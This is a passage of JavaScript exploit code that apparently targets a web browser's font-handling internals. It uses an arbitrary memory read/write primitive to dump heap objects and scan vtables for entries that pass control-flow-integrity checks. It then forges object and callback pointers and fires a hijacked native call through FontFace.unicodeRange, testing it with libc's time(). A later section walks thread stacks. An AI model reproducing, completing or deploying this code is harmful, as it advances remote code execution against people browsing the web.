                        var kCliVal = krVal(krR64(addWords(kImplP[0], kImplP[1], 8), 0));
                        if (kCliVal < 0x1000000000 || kCliVal >= 0x1004000000) continue;
                        var kCliP = kSplit(kCliVal);
                        var kCliVt = krVal(krR64(kCliP, 0));
                        if (kCliVt === kModVal + 0x324d908) kSetCliP = [kCliP[0], kCliP[1]];
                        if (kBucketLines.length < 12) {
                          kBucketLines.push(
                            'b' + kbi + '=impl:' + kTagVal(kImplVal) + ',rc=' + kImplRef + ',cli:' + kTagVal(kCliVal) + ',vt:' + kTagVal(kCliVt),
                          );
                        }
                        if (kClientDumps < 4) {
                          sb(
                            'KRECON_CLIENT_OBJ_' + kClientDumps,
                            'c=' + kTagVal(kCliVal) + '|vt=' + kTagVal(kCliVt) + '|' + kDumpQ(kCliP, 0x90),
                          );
                          kClientDumps++;
                        }
                      }
                      sb('KRECON_FACE_CLIENTLIST', kBucketLines.join(';'));
                    }
                  }
                  var kFontFaceP = sr2Sub(kClient[0], kClient[1], 0x20);
                  sb('KRECON_FONTFACE_OBJ', 'p=' + krHex(kFontFaceP) + '|' + kDumpQ(kFontFaceP, 0x60));
                  var kLiveObsVal = 0;
                  var kLiveCbVal = 0;
                  var kLiveCbVtVal = 0;
                  var kLiveCapVal = 0;
                  if (kSetCliP) {
                    var kObsTblVal = kQ64(addWords(kSetCliP[0], kSetCliP[1], 0x58));
                    sb('KRECON_OBS_SET', 'cli=' + krHex(kSetCliP) + '|tbl=' + kTagVal(kObsTblVal));
                    if (kObsTblVal >= 0x1000000000 && kObsTblVal < 0x1004000000) {
                      var kObsTblP = kSplit(kObsTblVal);
                      krBase(sr2Sub(kObsTblP[0], kObsTblP[1], 16));
                      var kObsOuterSize = (bView[12] | (bView[13] << 8) | (bView[14] << 16) | (bView[15] << 24)) >>> 0;
                      sb(
                        'KRECON_OBS_META',
                        'del=' + ((bView[0] | (bView[1] << 8) | (bView[2] << 16) | (bView[3] << 24)) >>> 0) +
                          ',key=' + ((bView[4] | (bView[5] << 8) | (bView[6] << 16) | (bView[7] << 24)) >>> 0) +
                          ',mask=' + ((bView[8] | (bView[9] << 8) | (bView[10] << 16) | (bView[11] << 24)) >>> 0) +
                          ',size=' + kObsOuterSize,
                      );
                      if (kObsOuterSize > 0 && kObsOuterSize <= 64) {
                        for (var obi = 0; obi < kObsOuterSize; obi++) {
                          var oImplVal = kQ64(addWords(kObsTblP[0], kObsTblP[1], obi * 8));
                          if (oImplVal < 0x1000000000 || oImplVal >= 0x1004000000) continue;
                          var oImplP = kSplit(oImplVal);
                          var oRef = krR32(oImplP, 0);
                          var oObsVal = kQ64(addWords(oImplP[0], oImplP[1], 8));
                          if (oObsVal < 0x1000000000 || oObsVal >= 0x1004000000) continue;
                          var oObsP = kSplit(oObsVal);
                          var oWf = kQ64(oObsP);
                          var oCb = kQ64(addWords(oObsP[0], oObsP[1], 8));
                          if (!kLiveObsVal && oCb >= 0x1000000000 && oCb < 0x1004000000) {
                            var oCbP0 = kSplit(oCb);
                            kLiveObsVal = oObsVal;
                            kLiveCbVal = oCb;
                            kLiveCbVtVal = kQ64(oCbP0);
                            kLiveCapVal = kQ64(addWords(oCbP0[0], oCbP0[1], 8));
                          }
                          sb(
                            'KRECON_OBS_ENTRY',
                            'bi=' + obi + '|impl=' + kTagVal(oImplVal) + '|rc=' + oRef + '|obs=' + kTagVal(oObsVal) +
                              '|wf=' + kTagVal(oWf) + '|cb=' + kTagVal(oCb),
                          );
                          sb('KRECON_OBS_BODY', 'obs=' + kTagVal(oObsVal) + '|' + kDumpQ(oObsP, 0x18));
                          if (oCb >= 0x1000000000 && oCb < 0x1004000000) {
                            var oCbP = kSplit(oCb);
                            sb('KRECON_OBS_CB', 'cb=' + kTagVal(oCb) + '|' + kDumpQ(oCbP, 0x20));
                          }
                        }
                      }
                    }
                  }

                  // Dump the live CSSFontSelector object (captured by the live observer wrapper).
                  function kDumpRaw(p, len) {
                    var out = [];
                    krBase(p);
                    for (var o = 0; o < len; o += 8) {
                      var rlo = (
                        bView[o] | (bView[o + 1] << 8) | (bView[o + 2] << 16) | (bView[o + 3] << 24)
                      ) >>> 0;
                      var rhi = (
                        bView[o + 4] | (bView[o + 5] << 8) | (bView[o + 6] << 16) | (bView[o + 7] << 24)
                      ) >>> 0;
                      out.push('0x' + o.toString(16) + '=' + hex32(rhi) + ':' + hex32(rlo));
                    }
                    return out.join(',');
                  }
                  if (kLiveCapVal >= 0x1000000000 && kLiveCapVal < 0x1004000000) {
                    var kCapP = kSplit(kLiveCapVal);
                    sb(
                      'KRECON_SELPTR',
                      'cap=' + kHex64(kLiveCapVal) +
                        '|setcli=' + (kSetCliP ? kHex64(sr2AddrVal(kSetCliP[0], kSetCliP[1])) : 'none'),
                    );
                    for (var ksc = 0; ksc < 6; ksc++) {
                      sb(
                        'KRECON_SEL_' + ksc,
                        'off=0x' + (ksc * 0x80).toString(16) + '|' + kDumpRaw(addWords(kCapP[0], kCapP[1], ksc * 0x80), 0x80),
                      );
                    }
                  }
                  // Scan module data for CallableWrapper vtables [0x1750, 0x4e0c0, slot2].
                  if (kLiveCbVtVal >= kModVal && kLiveCbVtVal < kModVal + 0x4000000) {
                    sb('KRECON_LIVEVT_ENTRIES', 'vt=0x' + (kLiveCbVtVal - kModVal).toString(16) + '|' + kDumpQ(kSplit(kLiveCbVtVal), 0x20));
                    var kLiveVtHdr = krR64(sr2Sub(kLiveCbVtVal % 4294967296, Math.floor(kLiveCbVtVal / 4294967296), 0x10), 0);
                    var kLiveVtP = sr2Sub(kLiveCbVtVal % 4294967296, Math.floor(kLiveCbVtVal / 4294967296), 0x10);
                    var kLiveVtHdrQ = krR64(kLiveVtP, 0);
                    sb('KRECON_LIVEVT_HDR', 'm16=' + kHex64(kLiveVtHdrQ[0] + kLiveVtHdrQ[1] * 4294967296));
                  }
                  // Clang LTO CFI groups valid vtable address points for a static type into
                  // contiguous 0x40-stride blocks. Walk the block around candidate 0x3142570.
                  var kBlockCands = [];
                  try {
                    function kVtInfo(kvrva) {
                      if (kvrva < 0x20) return null;
                      var kvp = addWords(kModP[0], kModP[1], kvrva - 0x10);
                      krBase(kvp);
                      function kq(off) {
                        var qlo = (bView[off] | (bView[off + 1] << 8) | (bView[off + 2] << 16) | (bView[off + 3] << 24)) >>> 0;
                        var qhi = (bView[off + 4] | (bView[off + 5] << 8) | (bView[off + 6] << 16) | (bView[off + 7] << 24)) >>> 0;
                        return sr2AddrVal(qlo, qhi);
                      }
                      var h0 = kq(0);
                      var h1 = kq(8);
                      if (h0 !== 0 || h1 !== 0) return null;
                      var s0 = kq(16);
                      var s1 = kq(24);
                      var s2 = kq(32);
                      function isCode(kv) {
                        return kv >= kModVal + 0x1000 && kv < kModVal + 0x2d00000;
                      }
                      if (!isCode(s0) || !isCode(s1) || !isCode(s2)) return null;
                      return { s0: s0, s1: s1, s2: s2 };
                    }
                    var kProbeRva = 0x3142570;
                    if (kVtInfo(kProbeRva)) {
                      var kBlkStart = kProbeRva;
                      var kBlkEnd = kProbeRva;
                      for (var kbw = 0; kbw < 4096; kbw++) {
                        if (!kVtInfo(kBlkStart - 0x40)) break;
                        kBlkStart -= 0x40;
                      }
                      for (var kbf = 0; kbf < 4096; kbf++) {
                        if (!kVtInfo(kBlkEnd + 0x40)) break;
                        kBlkEnd += 0x40;
                      }
                      var kBlkCount = (kBlkEnd - kBlkStart) / 0x40 + 1;
                      var kSlotRep = {};
                      var kSlotCnt = {};
                      var kTrivial = 0;
                      for (var kbr = kBlkStart; kbr <= kBlkEnd; kbr += 0x40) {
                        var kinf = kVtInfo(kbr);
                        if (!kinf) continue;
                        if (kinf.s0 === kModVal + 0x1750 && kinf.s1 === kModVal + 0x4e0c0) {
                          kTrivial++;
                          var ks2 = kinf.s2 - kModVal;
                          if (kSlotRep[ks2] === undefined) {
                            kSlotRep[ks2] = kbr;
                            kSlotCnt[ks2] = 1;
                          } else {
                            kSlotCnt[ks2]++;
                          }
                        }
                      }
                      var kSlotNums = [];
                      for (var ks2s in kSlotRep) {
                        if (Object.prototype.hasOwnProperty.call(kSlotRep, ks2s)) kSlotNums.push(parseInt(ks2s, 10));
                      }
                      kSlotNums.sort(function (ka, kb) {
                        return Math.abs(ka - 0x7e0b60) - Math.abs(kb - 0x7e0b60);
                      });
                      var kBlockLines = [];
                      for (var kbi2 = 0; kbi2 < kSlotNums.length; kbi2++) {
                        var ksrva = kSlotNums[kbi2];
                        kBlockLines.push('s2=0x' + ksrva.toString(16) + '|vt=0x' + kSlotRep[ksrva].toString(16));
                        kBlockCands.push({ vt: kSlotRep[ksrva], s2: ksrva });
                      }
                      sb(
                        'KRECON_CFI_BLOCK',
                        'start=0x' + kBlkStart.toString(16) + '|end=0x' + kBlkEnd.toString(16) +
                          '|count=' + kBlkCount + '|trivial=' + kTrivial + '|unique_s2=' + kSlotNums.length,
                      );
                      sb('KRECON_CFI_LIST_A', kBlockLines.slice(0, 25).join(','));
                      sb('KRECON_CFI_LIST_B', kBlockLines.slice(25, 50).join(','));
                      sb('KRECON_CFI_LIST_C', kBlockLines.slice(50, 75).join(','));
                      sb('KRECON_CFI_LIST_D', kBlockLines.slice(75, 100).join(','));
                      var kDupNums = kSlotNums.slice().sort(function (ka, kb) {
                        return kSlotCnt[kb] - kSlotCnt[ka] || ka - kb;
                      });
                      var kDupLines = [];
                      for (var kdi = 0; kdi < kDupNums.length && kdi < 40; kdi++) {
                        var kds2 = kDupNums[kdi];
                        kDupLines.push('0x' + kds2.toString(16) + ':n' + kSlotCnt[kds2] + '@0x' + kSlotRep[kds2].toString(16));
                      }
                      sb('KRECON_CFI_DUP_A', kDupLines.slice(0, 20).join(','));
                      sb('KRECON_CFI_DUP_B', kDupLines.slice(20, 40).join(','));
                      var kClusCnt = [];
                      for (var kcci = 0; kcci < kSlotNums.length; kcci++) {
                        var kcs2 = kSlotNums[kcci];
                        if (kcs2 >= 0x10ade00 && kcs2 <= 0x10ae070) {
                          kClusCnt.push(
                            '0x' + kcs2.toString(16) + ':n' + kSlotCnt[kcs2] + '@0x' + kSlotRep[kcs2].toString(16),
                          );
                        }
                      }
                      kClusCnt.sort();
                      sb('KRECON_CFI_CLUSCNT', kClusCnt.join(','));
                      var kByS2 = kBlockCands.slice().sort(function (ka, kb) {
                        return ka.s2 - kb.s2;
                      });
                      for (var kch = 0; kch * 20 < kByS2.length && kch < 20; kch++) {
                        var kchLines = [];
                        for (var kce = kch * 20; kce < (kch + 1) * 20 && kce < kByS2.length; kce++) {
                          kchLines.push('0x' + kByS2[kce].s2.toString(16) + '>0x' + kByS2[kce].vt.toString(16));
                        }
                        sb('KRECON_CFI_S2_' + kch, kchLines.join(','));
                      }
                    } else {
                      sb('KRECON_CFI_BLOCK', 'probe_not_vtable');
                    }
                  } catch (eCfiBlk) {
                    sb('KRECON_CFI_BLOCK', 'err=' + encodeURIComponent(String((eCfiBlk && eCfiBlk.message) || eCfiBlk).slice(0, 80)));
                  }
                  var kScanRva = 0x3100000;
                  var kScanLen = 0;
                  krBase(addWords(kModP[0], kModP[1], kScanRva));
                  var kWrapCount = 0;
                  var kWrapBig = 0;
                  var kTargetRva = 0x7e0b60;
                  var kQ0Exp = kModVal + 0x1750;
                  var kQ1Exp = kModVal + 0x4e0c0;
                  var kSlotCounts = {};
                  var kSlotRep = {};
                  for (var kso = 0; kso + 24 <= kScanLen; kso += 8) {
                    var a0 = (
                      bView[kso] | (bView[kso + 1] << 8) | (bView[kso + 2] << 16) | (bView[kso + 3] << 24)
                    ) >>> 0;
                    var a1 = (
                      bView[kso + 4] | (bView[kso + 5] << 8) | (bView[kso + 6] << 16) | (bView[kso + 7] << 24)
                    ) >>> 0;
                    var v0 = a1 * 4294967296 + a0;
                    if (v0 !== kQ0Exp) continue;
                    var b0 = (
                      bView[kso + 8] | (bView[kso + 9] << 8) | (bView[kso + 10] << 16) | (bView[kso + 11] << 24)
                    ) >>> 0;
                    var b1 = (
                      bView[kso + 12] | (bView[kso + 13] << 8) | (bView[kso + 14] << 16) | (bView[kso + 15] << 24)
                    ) >>> 0;
                    var v1 = b1 * 4294967296 + b0;
                    if (v1 !== kQ1Exp) continue;
                    var c0 = (
                      bView[kso + 16] | (bView[kso + 17] << 8) | (bView[kso + 18] << 16) | (bView[kso + 19] << 24)
                    ) >>> 0;
                    var c1 = (
                      bView[kso + 20] | (bView[kso + 21] << 8) | (bView[kso + 22] << 16) | (bView[kso + 23] << 24)
                    ) >>> 0;
                    var v2 = c1 * 4294967296 + c0;
                    if (v2 < kModVal + 0x1000 || v2 >= kModVal + 0x2d00000) continue;
                    kWrapCount++;
                    var rva2 = v2 - kModVal;
                    if (rva2 > 0x900000) kWrapBig++;
                    var skey = '0x' + rva2.toString(16);
                    if (kSlotCounts[skey] === undefined) {
                      kSlotCounts[skey] = 1;
                      kSlotRep[skey] = kScanRva + kso;
                    } else {
                      kSlotCounts[skey]++;
                    }
                  }
                  var kSlotKeys = [];
                  for (var skk in kSlotCounts) {
                    if (Object.prototype.hasOwnProperty.call(kSlotCounts, skk)) kSlotKeys.push(skk);
                  }
                  kSlotKeys.sort(function (ka, kb) {
                    return Math.abs(parseInt(ka, 16) - kTargetRva) - Math.abs(parseInt(kb, 16) - kTargetRva);
                  });
                  var kSlotLines = [];
                  for (var ksi2 = 0; ksi2 < kSlotKeys.length && ksi2 < 75; ksi2++) {
                    var skey2 = kSlotKeys[ksi2];
                    kSlotLines.push(
                      '0x' + parseInt(skey2, 16).toString(16) + ':n' + kSlotCounts[skey2] + '@0x' + kSlotRep[skey2].toString(16),
                    );
                  }
                  sb('KRECON_SLOT_NEAR_A', kSlotLines.slice(0, 25).join(','));
                  sb('KRECON_SLOT_NEAR_B', kSlotLines.slice(25, 50).join(','));
                  sb('KRECON_SLOT_NEAR_C', kSlotLines.slice(50, 75).join(','));
                  var kTopKeys = kSlotKeys.slice().sort(function (ka, kb) {
                    return kSlotCounts[kb] - kSlotCounts[ka];
                  });
                  var kTopLines = [];
                  for (var kti = 0; kti < kTopKeys.length && kti < 25; kti++) {
                    var ktkey = kTopKeys[kti];
                    kTopLines.push(
                      '0x' + parseInt(ktkey, 16).toString(16) + ':n' + kSlotCounts[ktkey] + '@0x' + kSlotRep[ktkey].toString(16),
                    );
                  }
                  sb('KRECON_SLOT_TOP', kTopLines.join(','));
                  sb(
                    'KRECON_WRAP_SCAN',
                    'total=' + kWrapCount + '|big=' + kWrapBig + '|unique_slot2=' + kSlotKeys.length + '|exact_7e0b60=' + (kSlotCounts['0x7e0b60'] || 0),
                  );

                  // Test the galberik callback graph with a harmless one-arg target (libc time GOT[339]).
                  var kTargetFaceJS = null;
                  try {
                    var kKeep = window.__rcKeep || [];
                    for (var kki = 0; kki < kKeep.length; kki++) {
                      try {
                        if (kKeep[kki] && String(kKeep[kki].family) === 'RCS3Fam') {
                          kTargetFaceJS = kKeep[kki];
                          break;
                        }
                      } catch (eKk) {}
                    }
                  } catch (eKeep) {}
                  if (!kTargetFaceJS) {
                    try {
                      var kIt = document.fonts[Symbol.iterator]();
                      for (var kst = kIt.next(); !kst.done; kst = kIt.next()) {
                        try {
                          if (kst.value && String(kst.value.family) === 'RCS3Fam') kTargetFaceJS = kst.value;
                        } catch (eFam) {}
                      }
                    } catch (eIt) {}
                  }
                  sb('KRECON_TARGETFACE', 'found=' + (kTargetFaceJS ? 1 : 0));
                  if (kTargetFaceJS) {
                    function gPut32(a, off, x) {
                      x = x >>> 0;
                      for (var j = 0; j < 4; j++) a[off + j] = (x >>> (8 * j)) & 255;
                    }
                    function gPut64(a, off, x) {
                      gPut32(a, off, (x % 4294967296) >>> 0);
                      gPut32(a, off + 4, Math.floor(x / 4294967296) >>> 0);
                    }
                    function wPut64(off, x) {
                      gPut32(winView, off, (x % 4294967296) >>> 0);
                      gPut32(winView, off + 4, Math.floor(x / 4294967296) >>> 0);
                    }
                    var kPropsQ = krR64(kFace, 8);
                    var kPropsVal = sr2AddrVal(kPropsQ[0], kPropsQ[1]);
                    var kPropTag = krR32(kFace, 0x10);
                    var kFaceVal = sr2AddrVal(kFace[0], kFace[1]);
                    var kS0Val = sr2AddrVal(s0.baseLo, s0.baseHi);
                    var kCallVal = kS0Val + 0x180;
                    var kArgVal = kS0Val + 0x280;
                    var kTimeQ = krR64(addWords(kModP[0], kModP[1], 0x3352240 + 339 * 8), 0);
                    var kTimeVal = sr2AddrVal(kTimeQ[0], kTimeQ[1]);
                    var kRetVal = kModVal + 0x1750;
                    var kExtWeakVal = kS0Val + 0x100;
                    var kExtObsVal = kS0Val + 0x120;
                    var kCandidateVt = 0x3142570;
                    var kGetpidVal = kLkVal + 0xf890;
                    // Stage0 buffer is 0x350 bytes.
                    // G1: candidate 0x3142570 with callable fields and arg-buffer memory filled with
                    // kArgVal (self-referential valid pointer). Any capture/deref argument reaching
                    // time() writes a timestamp at 0x280.
                    // G2-G4: next nearest unique slot2 candidates with the same filled layout.
                    var kStages = [];
                    var kSkipVt = { '51651952': 1, '51665584': 1, '51726368': 1, '51835520': 1, '51835584': 1, '51652080': 1, '51652272': 1, '51657072': 1, '51651696': 1, '51651568': 1, '51651504': 1, '51672048': 1, '51672112': 1, '51672368': 1, '51672624': 1 };
                    var kSkipS2 = { '8261120': 1, '9557392': 1, '8265728': 1, '8261072': 1, '8261104': 1, '8296400': 1, '8297296': 1, '8316432': 1, '8203520': 1, '8198304': 1, '8198176': 1, '17489408': 1, '17489472': 1, '17489632': 1, '17489856': 1 };
                    var kPrioritySpecs = [
                      { vt: 0x31426b0, ignoreSkip: 1 }, { vt: 0x31426b0, rev: 1, ignoreSkip: 1 },
                      { vt: 0x3142570, ignoreSkip: 1 }, { vt: 0x3142570, rev: 1, ignoreSkip: 1 },
                      { vt: 0x3147630 }, { vt: 0x3147670 }, { vt: 0x31476b0 },
                      { vt: 0x3147530, rev: 1, ignoreSkip: 1 },
                      { vt: 0x3147430, rev: 1, ignoreSkip: 1 },
                      { vt: 0x3147630, rev: 1, ignoreSkip: 1 },
                      { vt: 0x3147670, rev: 1, ignoreSkip: 1 },
                      { vt: 0x31476b0, rev: 1, ignoreSkip: 1 },
                      { vt: 0x3147470 }, { vt: 0x31474b0 }, { vt: 0x3147570 }, { vt: 0x31475b0 }, { vt: 0x31476f0 },
                      { vt: 0x31474f0 }, { vt: 0x3147730 }, { vt: 0x31475f0 }, { vt: 0x3147770 }, { vt: 0x31477f0 },
                      { vt: 0x3147370 }, { vt: 0x31473b0 }, { vt: 0x3147930 }, { vt: 0x3147970 },
                    ];
                    var kSeenStageVt = {};
                    for (var kpi = 0; kpi < kPrioritySpecs.length; kpi++) {
                      var kps = kPrioritySpecs[kpi];
                      var kpvt = kps.vt;
                      if ((kSkipVt[kpvt] && !kps.ignoreSkip) || kSeenStageVt[kpvt + (kps.rev ? ':r' : ':n')]) continue;
                      kSeenStageVt[kpvt + (kps.rev ? ':r' : ':n')] = 1;
                      kStages.push({
                        name: 'C' + kStages.length,
                        range: 'U+0-7F',
                        ptr: kExtObsVal,
                        target: kTimeVal,
                        vt: kpvt,
                        rev: kps.rev ? 1 : 0,
                        fill: 0,
                        fillArg: 0,
                        argSafe: 1,
                        diff: kStages.length === 0 ? 1 : 0,
                        resOff: 0x280,
                      });
                    }
                    for (var kci = 0; kci < kBlockCands.length && kStages.length < 32; kci++) {
                      var kbc = kBlockCands[kci];
                      if (kSkipVt[kbc.vt] || kSkipS2[kbc.s2] || kSeenStageVt[kbc.vt + ':n']) continue;
                      kSeenStageVt[kbc.vt + ':n'] = 1;
                      kStages.push({
                        name: 'B' + kStages.length,
                        range: 'U+0-7F',
                        ptr: kExtObsVal,
                        target: kTimeVal,
                        vt: kbc.vt,
                        fill: 0,
                        fillArg: 0,
                        argSafe: 1,
                        diff: kStages.length === 0 ? 1 : 0,
                        resOff: 0x280,
                      });
                    }
                    if (!kStages.length) {
                      kStages.push({ name: 'B0', range: 'U+0-7F', ptr: kExtObsVal, target: kTimeVal, vt: 0x31425f0, fill: 0, fillArg: 0, diff: 1, resOff: 0x280 });
                    }
                    for (var ksi = 0; ksi < kStages.length; ksi++) {
                      var kstg = kStages[ksi];
                      if (kstg.livecb && !kLiveCbVal) {
                        sb('KRECON_STAGE_' + kstg.name + '_SKIP', 'no_livecb');
                        continue;
                      }
                      var kTargetVal = kstg.target;
                      var kVtVal = kstg.vtFake || kModVal + kstg.vt;
                      for (var kzi = 0; kzi < 0xd0; kzi++) winView[0x280 + kzi] = 0;
                      for (var kzj = 0; kzj < 0x100; kzj++) winView[0x180 + kzj] = 0;
                      wPut64(0x180, kVtVal);
                      if (kstg.rev) {
                        wPut64(0x188, kTargetVal);
                        wPut64(0x190, kArgVal);
                      } else {
                        wPut64(0x188, kArgVal);
                        wPut64(0x190, kTargetVal);
                      }
                      if (kstg.fill) {
                        for (var kzf = 0; kzf < 0xe8; kzf += 8) wPut64(0x198 + kzf, kArgVal);
                      }
                      if (kstg.fillArg) {
                        for (var kzfa = 0; kzfa < 0xd0; kzfa += 8) wPut64(0x280 + kzfa, kArgVal);
                      }
                      if (kstg.arg0) {
                        wPut64(0x280, kArgVal);
                      }
                      if (kstg.argSafe) {
                        wPut64(0x280, kGetpidVal);
                      }
                      wPut64(0x100, 0x100);
                      wPut64(0x108, kstg.ptr);
                      wPut64(0x120, kExtWeakVal);
                      wPut64(0x128, kstg.livecb ? kLiveCbVal : kCallVal);
                      var kg = new Array(192);
                      for (var kgi = 0; kgi < 192; kgi++) kg[kgi] = 0;
                      var kClientObj = kFaceVal + 0x18;
                      var kOuterBucket = kFaceVal + 0x3c;
                      var kWrapper = kFaceVal + 0x80;
                      var kObsBucket = kFaceVal + 0xa8;
                      gPut32(kg, 0, 0x100);
                      gPut64(kg, 8, kPropsVal);
                      gPut64(kg, 16, kPropTag);
                      gPut64(kg, 0x18, kModVal + 0x324d908);
                      gPut64(kg, 0x28, 0x100);
                      gPut32(kg, 0x30, 1);
                      gPut32(kg, 0x34, 0);
                      gPut32(kg, 0x38, 1);
                      gPut64(kg, 0x3c, kWrapper);
                      gPut64(kg, 0x50, 0);
                      gPut64(kg, 0x58, kOuterBucket);
                      gPut32(kg, 0x60, 0);
                      gPut32(kg, 0x64, 512);
                      gPut64(kg, 0x70, kObsBucket);
                      gPut32(kg, 0x78, 0);
                      gPut32(kg, 0x7c, 512);
                      gPut64(kg, 0x80, 0x100);
                      gPut64(kg, 0x88, kClientObj);
                      gPut32(kg, 0x98, 0);
                      gPut32(kg, 0x9c, 1);
                      gPut32(kg, 0xa0, 0);
                      gPut32(kg, 0xa4, 1);
                      gPut64(kg, 0xa8, kExtWeakVal);
                      krBase(kFace);
                      for (var kgw = 0; kgw < 192; kgw++) bView[kgw] = kg[kgw];
                      sb(
                        'KRECON_STAGE_' + kstg.name + '_PRE',
                        'mode=ext' +
                          '|face=' + krHex(kFace) +
                          '|call=' + kHex64(kCallVal) +
                          '|arg=' + kHex64(kArgVal) +
                          '|target=' + kHex64(kTargetVal) +
                          '|vt=' + ((kstg.vtFake ? 'fake' : 'M+0x' + kstg.vt.toString(16))) +
                          (kstg.rev ? '|rev=1' : '') +
                          '|weak=' + kHex64(kExtWeakVal) +
                          '|obs=' + kHex64(kExtObsVal) +
                          '|obsptr=' + kHex64(kstg.ptr) +
                          '|livecb=' + kHex64(kLiveCbVal) +
                          '|livevt=' + kHex64(kLiveCbVtVal) +
                          '|ptag=' + kPropTag +
                          '|prop=' + kHex64(kPropsVal),
                      );
                      var kBeforeBuf = null;
                      if (kstg.diff) {
                        kBeforeBuf = new Uint8Array(0x350);
                        for (var kb = 0; kb < 0x350; kb++) kBeforeBuf[kb] = winView[kb];
                      }
                      var kTrigOk = 1;
                      var kTrigErr = '';
                      try {
                        kTargetFaceJS.unicodeRange = kstg.range;
                      } catch (eTrig) {
                        kTrigOk = 0;
                        kTrigErr =
                          'name=' + encodeURIComponent(String((eTrig && eTrig.name) || eTrig)) +
                          '|msg=' + encodeURIComponent(String((eTrig && eTrig.message) || '').slice(0, 80));
                      }
                      var kDiffs = [];
                      if (kBeforeBuf) {
                        for (var kd = 0; kd < 0x348; kd += 8) {
                          var kOld = (
                            kBeforeBuf[kd] | (kBeforeBuf[kd + 1] << 8) | (kBeforeBuf[kd + 2] << 16) | (kBeforeBuf[kd + 3] << 24)
                          ) >>> 0;
                          var kOldH = (
                            kBeforeBuf[kd + 4] | (kBeforeBuf[kd + 5] << 8) | (kBeforeBuf[kd + 6] << 16) | (kBeforeBuf[kd + 7] << 24)
                          ) >>> 0;
                          var kNew = (
                            winView[kd] | (winView[kd + 1] << 8) | (winView[kd + 2] << 16) | (winView[kd + 3] << 24)
                          ) >>> 0;
                          var kNewH = (
                            winView[kd + 4] | (winView[kd + 5] << 8) | (winView[kd + 6] << 16) | (winView[kd + 7] << 24)
                          ) >>> 0;
                          if (kOld !== kNew || kOldH !== kNewH) {
                            if (kDiffs.length < 24) {
                              kDiffs.push('0x' + kd.toString(16) + ':' + hex32(kNewH) + ':' + hex32(kNew));
                            }
                          }
                        }
                      }
                      var kResOff = kstg.resOff || 0x280;
                      var kResLo = (
                        winView[kResOff] | (winView[kResOff + 1] << 8) | (winView[kResOff + 2] << 16) | (winView[kResOff + 3] << 24)
                      ) >>> 0;
                      var kResHi = (
                        winView[kResOff + 4] | (winView[kResOff + 5] << 8) | (winView[kResOff + 6] << 16) | (winView[kResOff + 7] << 24)
                      ) >>> 0;
                      var kTsOff = -1;
                      var kTsLo = 0;
                      for (var kts = 0; kts < 0x350; kts += 8) {
                        var ktsLo = (
                          winView[kts] | (winView[kts + 1] << 8) | (winView[kts + 2] << 16) | (winView[kts + 3] << 24)
                        ) >>> 0;
                        var ktsHi = (
                          winView[kts + 4] | (winView[kts + 5] << 8) | (winView[kts + 6] << 16) | (winView[kts + 7] << 24)
                        ) >>> 0;
                        if (ktsHi === 0 && ktsLo > 0x3b9aca00) {
                          kTsOff = kts;
                          kTsLo = ktsLo;
                          break;
                        }
                      }
                      if (kBeforeBuf) sb('KRECON_STAGE_' + kstg.name + '_DIFF', kDiffs.join(','));
                      sb('KRECON_STAGE_' + kstg.name + '_RET', kTrigOk ? 'ok=1' : 'ok=0|' + kTrigErr);
                      sb('KRECON_STAGE_' + kstg.name + '_TS', 'off=' + (kTsOff >= 0 ? '0x' + kTsOff.toString(16) : 'none') + '|lo=' + hex32(kTsLo));
                      var kResOk = kTsOff >= 0;
                      sb(
                        'KRECON_STAGE_' + kstg.name + '_RES',
                        'lo=' + hex32(kResLo) + '|hi=' + hex32(kResHi) + '|ok=' + (kResOk ? 1 : 0),
                      );
                      if (kResOk) {
                        sb(
                          'KRECON_CALL_WIN',
                          'stage=' + kstg.name + '|vt=' + (kstg.vtFake ? 'fake' : 'M+0x' + kstg.vt.toString(16)) + '|off=0x' + kTsOff.toString(16) + '|lo=' + hex32(kTsLo),
                        );
                        break;
                      }
                    }
                  }
                  // Create a Blob worker after recon to confirm a real OS thread and inspect its stack.
                  var kWorkerRes = 'none';
                  try {
                    if (false && typeof Worker !== 'undefined') {
                      var kBlob = new Blob(
                        ['postMessage("boot");onmessage=function(e){postMessage("pong:"+e.data)};'],
                        { type: 'text/javascript' },
                      );
                      var kBlobUrl = URL.createObjectURL(kBlob);
                      window.__rcWorker = new Worker(kBlobUrl);
                      window.__rcWorker.onmessage = function (ev) {
                        try {
                          sb('KRECON_WORKER_MSG', 'data=' + String(ev && ev.data).slice(0, 60));
                        } catch (eM) {}
                      };
                      window.__rcWorker.onerror = function (ev) {
                        try {
                          sb(
                            'KRECON_WORKER_ERR',
                            'msg=' + encodeURIComponent(String((ev && ev.message) || ev).slice(0, 80)),
                          );
                        } catch (eE) {}
                      };
                      window.__rcWorker.postMessage('ping');
                      kWorkerRes = 'started';
                    } else {
                      kWorkerRes = 'absent';
                    }
                  } catch (eWk) {
                    kWorkerRes = 'err:' + String((eWk && eWk.name) || eWk).slice(0, 24);
                  }
                  sb('KRECON_WORKER', 'res=' + kWorkerRes);
                  if (kWorkerRes === 'started') {
                    setTimeout(function () {
                      try {
                        var kwHead = krR64(addWords(kLkP[0], kLkP[1], 0x6c218), 0);
                        var kwThr = kwHead;
                        var kwCount = 0;
                        var kwSeen = {};
                        var kwSizes = [];
                        var kwWorker = null;
                        for (var wti = 0; wti < 48; wti++) {
                          if (!krIsThreadPtr(kwThr)) break;
                          var kwKey = kwThr[0] + ':' + kwThr[1];
                          if (kwSeen[kwKey]) break;
                          kwSeen[kwKey] = 1;
                          var kwNext = krR64(kwThr, 0x38);
                          var kwStk = krR64(kwThr, 0xa8);
                          var kwSz = krR64(kwThr, 0xb0);
                          if (wti < 20) {
                            kwSizes.push(
                              kwCount + ':' + hex32(kwStk[0]) + ':' + hex32(kwStk[1]) + ':' + hex32(kwSz[0]) + ':' + hex32(kwSz[1]),
                            );
                          }
                          if (kwSz[0] === 0x80000 && kwSz[1] === 0) kwWorker = { stk: kwStk, sz: kwSz };
                          kwCount++;
                          kwThr = kwNext;
                        }
                        sb(
                          'KRECON_WORKER2',
                          'n=' + kwCount + '|ws=' + (kwWorker ? krHex(kwWorker.stk) : 'none') + '|' + kwSizes.join(';').slice(0, 900),
                        );
                        if (kwWorker) {
                          var kwStart = addWords(kwWorker.stk[0], kwWorker.stk[1], 0x7f000);
                          krBase(kwStart);
                          var kwHits = [];
                          var kwTotal = 0;
                          for (var wso = 0; wso + 8 <= 0x1000; wso += 8) {
                            var wlo = (
                              bView[wso] | (bView[wso + 1] << 8) | (bView[wso + 2] << 16) | (bView[wso + 3] << 24)
                            ) >>> 0;
                            var whi = (
                              bView[wso + 4] | (bView[wso + 5] << 8) | (bView[wso + 6] << 16) | (bView[wso + 7] << 24)
